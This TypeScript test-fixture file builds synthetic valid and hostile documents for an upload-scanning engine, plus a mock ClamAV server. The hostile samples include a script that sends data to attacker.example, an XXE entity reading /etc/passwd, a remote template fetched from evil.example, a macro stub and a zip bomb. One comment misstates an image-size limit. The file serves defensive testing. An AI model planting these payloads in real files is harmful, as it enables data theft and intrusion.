/**
 * GRIMS Stage Two — Phase 2B Document Security Engine
 * Synthetic Test Document Factory & Local TCP `zINSTREAM` Test Harness
 *
 * IMPORTANT: Generates strictly synthetic in-memory test files for automated
 * security verification. Never uses real client documents.
 */

import net from "node:net";
import * as CFB from "cfb";
import * as fflate from "fflate";
import { PDFDocument, StandardFonts } from "pdf-lib";
import sharp from "sharp";

const textEncoder = new TextEncoder();

/**
 * 1. Valid Synthetic PDF (`.pdf`)
 */
export async function buildValidSyntheticPdfBuffer(
  title = "GRIMS Synthetic Verification Dossier"
): Promise<Buffer> {
  const pdfDoc = await PDFDocument.create();
  pdfDoc.setTitle(title);
  pdfDoc.setAuthor("GRIMS Automated Security Test Suite");
  const page = pdfDoc.addPage([595.28, 841.89]);
  const font = await pdfDoc.embedFont(StandardFonts.Helvetica);
  page.drawText(title, {
    x: 50,
    y: 780,
    size: 14,
    font,
  });
  page.drawText("Synthetic test document — no real client PII.", {
    x: 50,
    y: 750,
    size: 11,
    font,
  });
  const bytes = await pdfDoc.save();
  return Buffer.from(bytes);
}

/**
 * Helper to pad an OLE CFB output buffer to a 512-byte sector boundary if needed
 */
function buildCfbSectorAlignedBuffer(cfbContainer: CFB.CFB$Container): Buffer {
  const raw = Buffer.from(
    CFB.write(cfbContainer, { type: "buffer" }) as unknown as Uint8Array
  );
  if (raw.byteLength >= 512 && (raw.byteLength - 512) % 512 === 0) {
    return raw;
  }
  const paddedLength = Math.max(1024, Math.ceil(raw.byteLength / 512) * 512);
  const aligned = Buffer.alloc(paddedLength, 0);
  raw.copy(aligned, 0);
  return aligned;
}

/**
 * 2. Valid Synthetic Legacy Word 97-2004 (`.doc`)
 */
export function buildValidSyntheticDocBuffer(): Buffer {
  const cfb = CFB.utils.cfb_new();
  const wordStream = Buffer.alloc(1024, 0);
  // Word FIB wIdent magic 0xA5EC at offset 0, fEncrypted = 0 at offset 0x0A
  wordStream.writeUInt16LE(0xa5ec, 0);
  wordStream.writeUInt16LE(0x00c1, 2); // nFib
  wordStream.writeUInt16LE(0x0000, 0x0a); // flags (fEncrypted bit 0x0100 is 0)
  wordStream.write("GRIMS Synthetic Word 97-2003 Test Document", 64, "utf8");
  CFB.utils.cfb_add(cfb, "/WordDocument", wordStream);
  CFB.utils.cfb_add(cfb, "/1Table", Buffer.alloc(512, 0));
  return buildCfbSectorAlignedBuffer(cfb);
}

/**
 * 3. Valid Synthetic Legacy Excel 97-2004 (`.xls`)
 */
export function buildValidSyntheticXlsBuffer(): Buffer {
  const cfb = CFB.utils.cfb_new();
  const workbookStream = Buffer.alloc(1024, 0);
  // BIFF8 BOF record (recordType 0x0809, length 16) followed by EOF record (0x000A, length 0)
  workbookStream.writeUInt16LE(0x0809, 0);
  workbookStream.writeUInt16LE(16, 2);
  workbookStream.writeUInt16LE(0x0600, 4); // BIFF8 version
  workbookStream.writeUInt16LE(0x0005, 6); // Workbook globals
  workbookStream.writeUInt16LE(0x000a, 20); // EOF record
  workbookStream.writeUInt16LE(0, 22);
  CFB.utils.cfb_add(cfb, "/Workbook", workbookStream);
  return buildCfbSectorAlignedBuffer(cfb);
}

/**
 * 4. Valid Synthetic Legacy PowerPoint 97-2004 (`.ppt`)
 */
export function buildValidSyntheticPptBuffer(): Buffer {
  const cfb = CFB.utils.cfb_new();
  const pptStream = Buffer.alloc(1024, 0);
  // PowerPoint Document container record (not CurrentUserAtom 0x0FF6)
  pptStream.writeUInt16LE(0x000f, 0);
  pptStream.writeUInt16LE(0x03e8, 2); // RT_Document (1000)
  pptStream.writeUInt32LE(64, 4);
  pptStream.write("GRIMS Synthetic PowerPoint 97-2003 Deck", 8, "utf8");
  CFB.utils.cfb_add(cfb, "/PowerPoint Document", pptStream);
  return buildCfbSectorAlignedBuffer(cfb);
}

/**
 * 5. Valid Synthetic OOXML Word (`.docx`)
 */
export function buildValidSyntheticDocxBuffer(): Buffer {
  const files: fflate.Zippable = {
    "[Content_Types].xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>`
    ),
    "_rels/.rels": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>`
    ),
    "word/document.xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>GRIMS Synthetic DOCX Test Document</w:t></w:r></w:p>
  </w:body>
</w:document>`
    ),
  };
  return Buffer.from(fflate.zipSync(files));
}

/**
 * 6. Valid Synthetic OOXML Excel (`.xlsx`)
 */
export function buildValidSyntheticXlsxBuffer(): Buffer {
  const files: fflate.Zippable = {
    "[Content_Types].xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
</Types>`
    ),
    "_rels/.rels": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
</Relationships>`
    ),
    "xl/workbook.xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheets>
    <sheet name="RepaymentSchedule" sheetId="1" r:id="rId1" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
  </sheets>
</workbook>`
    ),
  };
  return Buffer.from(fflate.zipSync(files));
}

/**
 * 7. Valid Synthetic OOXML PowerPoint (`.pptx`)
 */
export function buildValidSyntheticPptxBuffer(): Buffer {
  const files: fflate.Zippable = {
    "[Content_Types].xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/>
</Types>`
    ),
    "_rels/.rels": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/>
</Relationships>`
    ),
    "ppt/presentation.xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main">
  <p:sldIdLst/>
</p:presentation>`
    ),
  };
  return Buffer.from(fflate.zipSync(files));
}

/**
 * 8-11. Valid Synthetic Images (`.jpg`, `.jpeg`, `.png`, `.webp`)
 */
export async function buildValidSyntheticImageBuffer(
  format: "jpeg" | "png" | "webp",
  width = 160,
  height = 120
): Promise<Buffer> {
  const pipeline = sharp({
    create: {
      width,
      height,
      channels: 3,
      background: { r: 10, g: 25, b: 47 },
    },
  });
  if (format === "jpeg") {
    return pipeline.jpeg({ quality: 85 }).toBuffer();
  }
  if (format === "png") {
    return pipeline.png().toBuffer();
  }
  return pipeline.webp({ quality: 85 }).toBuffer();
}

/**
 * ============================================================================
 * Synthetic Malicious, Corrupt, Encrypted & Resource-Abuse Test Payloads
 * ============================================================================
 */

/**
 * Windows PE (`MZ`) executable disguised as a document
 */
export function buildFakeExecutableBuffer(): Buffer {
  const buf = Buffer.alloc(256, 0);
  buf[0] = 0x4d; // 'M'
  buf[1] = 0x5a; // 'Z'
  buf.write("This program cannot be run in DOS mode.", 64, "ascii");
  return buf;
}

/**
 * HTML/SVG script payload disguised as an image or document
 */
export function buildDisguisedHtmlScriptBuffer(): Buffer {
  return Buffer.from(
    `<!DOCTYPE html><html><body><script>fetch('https://attacker.example/steal')</script></body></html>`,
    "utf8"
  );
}

/**
 * Truncated/corrupt PDF missing trailer and `%%EOF`
 */
export function buildTruncatedPdfBuffer(): Buffer {
  return Buffer.from(
    "%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages ",
    "ascii"
  );
}

/**
 * PDF containing embedded `/JavaScript` active content
 */
export async function buildPdfWithEmbeddedJavaScriptBuffer(): Promise<Buffer> {
  const validPdf = await buildValidSyntheticPdfBuffer();
  // Inject a PDF object containing /S /JavaScript /JS before %%EOF
  const pdfStr = validPdf.toString("latin1");
  const injected = pdfStr.replace(
    "%%EOF",
    "\n99 0 obj\n<< /Type /Action /S /JavaScript /JS (app.alert('xss')) >>\nendobj\n%%EOF"
  );
  return Buffer.from(injected, "latin1");
}

/**
 * Encrypted PDF containing `/Encrypt` dictionary
 */
export async function buildEncryptedPdfBuffer(): Promise<Buffer> {
  const validPdf = await buildValidSyntheticPdfBuffer();
  const pdfStr = validPdf.toString("latin1");
  const injected = pdfStr.replace(
    "%%EOF",
    "\n98 0 obj\n<< /Filter /Standard /V 4 /R 4 /Length 128 >>\nendobj\ntrailer\n<< /Encrypt 98 0 R >>\n%%EOF"
  );
  return Buffer.from(injected, "latin1");
}

/**
 * Legacy `.doc` OLE containing VBA macro storage (`/Macros/VBA/_VBA_PROJECT_CUR`)
 */
export function buildLegacyDocWithVbaMacrosBuffer(): Buffer {
  const cfb = CFB.utils.cfb_new();
  const wordStream = Buffer.alloc(1024, 0);
  wordStream.writeUInt16LE(0xa5ec, 0);
  CFB.utils.cfb_add(cfb, "/WordDocument", wordStream);
  CFB.utils.cfb_add(
    cfb,
    "/Macros/VBA/_VBA_PROJECT_CUR",
    Buffer.from("Attribute VB_Name = \"AutoOpen\"\nSub AutoOpen()\nEnd Sub", "ascii")
  );
  return buildCfbSectorAlignedBuffer(cfb);
}

/**
 * Legacy `.xls` OLE containing BIFF8 `FILEPASS` (`0x002F`) encryption record
 */
export function buildEncryptedLegacyXlsBuffer(): Buffer {
  const cfb = CFB.utils.cfb_new();
  const workbookStream = Buffer.alloc(1024, 0);
  // BOF record (0x0809, length 16)
  workbookStream.writeUInt16LE(0x0809, 0);
  workbookStream.writeUInt16LE(16, 2);
  // FILEPASS record (0x002F, length 4) immediately after BOF
  workbookStream.writeUInt16LE(0x002f, 20);
  workbookStream.writeUInt16LE(4, 22);
  // EOF record (0x000A, length 0)
  workbookStream.writeUInt16LE(0x000a, 28);
  workbookStream.writeUInt16LE(0, 30);
  CFB.utils.cfb_add(cfb, "/Workbook", workbookStream);
  return buildCfbSectorAlignedBuffer(cfb);
}

/**
 * Encrypted OOXML (`.docx` / `.xlsx` / `.pptx`) wrapped in OLE `EncryptedPackage` + `EncryptionInfo`
 */
export function buildEncryptedOoxmlOleWrapperBuffer(): Buffer {
  const cfb = CFB.utils.cfb_new();
  CFB.utils.cfb_add(
    cfb,
    "/EncryptionInfo",
    Buffer.from([0x04, 0x00, 0x04, 0x00, 0x40, 0x00, 0x00, 0x00])
  );
  CFB.utils.cfb_add(cfb, "/EncryptedPackage", Buffer.alloc(512, 0xaa));
  return buildCfbSectorAlignedBuffer(cfb);
}

/**
 * OOXML `.docx` containing embedded `word/vbaProject.bin` macro payload
 */
export function buildDocxWithEmbeddedVbaProjectBuffer(): Buffer {
  const files: fflate.Zippable = {
    "[Content_Types].xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>`
    ),
    "_rels/.rels": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>`
    ),
    "word/document.xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>`
    ),
    "word/vbaProject.bin": Buffer.from("VBA_MACRO_BINARY_PAYLOAD", "ascii"),
  };
  return Buffer.from(fflate.zipSync(files));
}

/**
 * OOXML `.docx` containing XML Entity Expansion (`<!DOCTYPE` / `<!ENTITY`) XXE attack
 */
export function buildDocxWithXxeEntityBuffer(): Buffer {
  const files: fflate.Zippable = {
    "[Content_Types].xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>`
    ),
    "_rels/.rels": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>`
    ),
    "word/document.xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body>
</w:document>`
    ),
  };
  return Buffer.from(fflate.zipSync(files));
}

/**
 * OOXML `.docx` containing remote template injection (`TargetMode="External"`) in `.rels`
 */
export function buildDocxWithExternalTemplateInjectionBuffer(): Buffer {
  const files: fflate.Zippable = {
    "[Content_Types].xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>`
    ),
    "_rels/.rels": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>`
    ),
    "word/document.xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>`
    ),
    "word/_rels/settings.xml.rels": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/>
</Relationships>`
    ),
  };
  return Buffer.from(fflate.zipSync(files));
}

/**
 * High-compression-ratio ZIP bomb (> 100:1 compression ratio) disguised as `.docx`
 */
export function buildHighRatioZipBombDocxBuffer(): Buffer {
  // 2 MB of repeated 'A' bytes compresses to ~2 KB (ratio ~1000:1 > 100:1 limit)
  const repetitivePayload = new Uint8Array(2 * 1024 * 1024);
  repetitivePayload.fill(0x41);
  const files: fflate.Zippable = {
    "[Content_Types].xml": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>`
    ),
    "_rels/.rels": textEncoder.encode(
      `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>`
    ),
    "word/document.xml": [repetitivePayload, { level: 9 }],
  };
  return Buffer.from(fflate.zipSync(files));
}

/**
 * Corrupt PNG image with valid 8-byte PNG signature but truncated/corrupted IHDR/IDAT data
 */
export function buildCorruptPngBuffer(): Buffer {
  return Buffer.from([
    0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d,
    0x49, 0x48, 0x44, 0x52, 0xff, 0xff, 0xff, 0xff,
  ]);
}

/**
 * Synthetic PNG image with excessive dimensions (e.g., 8400 x 80 px, exceeding the 8000 px max dimension)
 */
export async function buildExcessiveDimensionPngBuffer(): Promise<Buffer> {
  return sharp({
    create: {
      width: 12400, // just over the 12,000 px limit
      height: 80,
      channels: 3,
      background: { r: 200, g: 50, b: 50 },
    },
  })
    .png()
    .toBuffer();
}

/**
 * ============================================================================
 * Ephemeral Local TCP `zINSTREAM` ClamAV Protocol Test Server
 * ============================================================================
 * Speaks the authentic ClamAV `zINSTREAM\0` and `zVERSION\0` protocol over a
 * local ephemeral TCP socket (`127.0.0.1:0`) so `ClamAvInstreamAdapter` can be
 * tested end-to-end across CLEAN, INFECTED, SCANNER_ERROR, and SCANNER_TIMEOUT.
 */
export type SimulatedClamAvMode =
  | "CLEAN"
  | "INFECTED"
  | "SCANNER_ERROR"
  | "SCANNER_TIMEOUT";

export interface LocalClamAvTestServerHandle {
  host: string;
  port: number;
  setMode: (mode: SimulatedClamAvMode) => void;
  close: () => Promise<void>;
}

export async function startLocalClamAvInstreamTestServer(
  initialMode: SimulatedClamAvMode = "CLEAN"
): Promise<LocalClamAvTestServerHandle> {
  let currentMode: SimulatedClamAvMode = initialMode;

  const server = net.createServer((socket) => {
    let buffer = Buffer.alloc(0);
    let inInstream = false;

    socket.on("data", (chunk: Buffer) => {
      buffer = Buffer.concat([buffer, chunk]);

      if (!inInstream) {
        if (buffer.subarray(0, 8).equals(Buffer.from("zVERSION\0", "ascii")) ||
            buffer.includes(Buffer.from("zVERSION\0", "ascii"))) {
          socket.write("ClamAV 1.4.1/27450/GRIMS-Local-Protocol-Mock\0");
          socket.end();
          return;
        }
        const instreamHeader = Buffer.from("zINSTREAM\0", "ascii");
        if (buffer.byteLength >= instreamHeader.byteLength) {
          if (
            buffer
              .subarray(0, instreamHeader.byteLength)
              .equals(instreamHeader)
          ) {
            inInstream = true;
            buffer = buffer.subarray(instreamHeader.byteLength);
          }
        }
      }

      if (inInstream) {
        // Parse 4-byte big-endian length-prefixed chunks until a 0-length terminator arrives
        while (buffer.byteLength >= 4) {
          const chunkLen = buffer.readUInt32BE(0);
          if (chunkLen === 0) {
            // End of stream reached!
            if (currentMode === "SCANNER_TIMEOUT") {
              // Hold socket open without replying so client socket timeout triggers
              return;
            }
            if (currentMode === "CLEAN") {
              socket.write("stream: OK\0");
            } else if (currentMode === "INFECTED") {
              socket.write("stream: Win.Test.EICAR_HDB-1 FOUND\0");
            } else {
              socket.write("stream: Instream size limit exceeded. ERROR\0");
            }
            socket.end();
            return;
          }

          if (buffer.byteLength < 4 + chunkLen) {
            // Wait for remaining bytes of this chunk
            return;
          }
          buffer = buffer.subarray(4 + chunkLen);
        }
      }
    });
  });

  await new Promise<void>((resolve, reject) => {
    server.once("error", reject);
    server.listen(0, "127.0.0.1", () => resolve());
  });

  const address = server.address();
  const port = typeof address === "object" && address ? address.port : 0;

  return {
    host: "127.0.0.1",
    port,
    setMode(mode: SimulatedClamAvMode) {
      currentMode = mode;
    },
    close() {
      return new Promise<void>((resolve) => {
        server.close(() => resolve());
      });
    },
  };
}
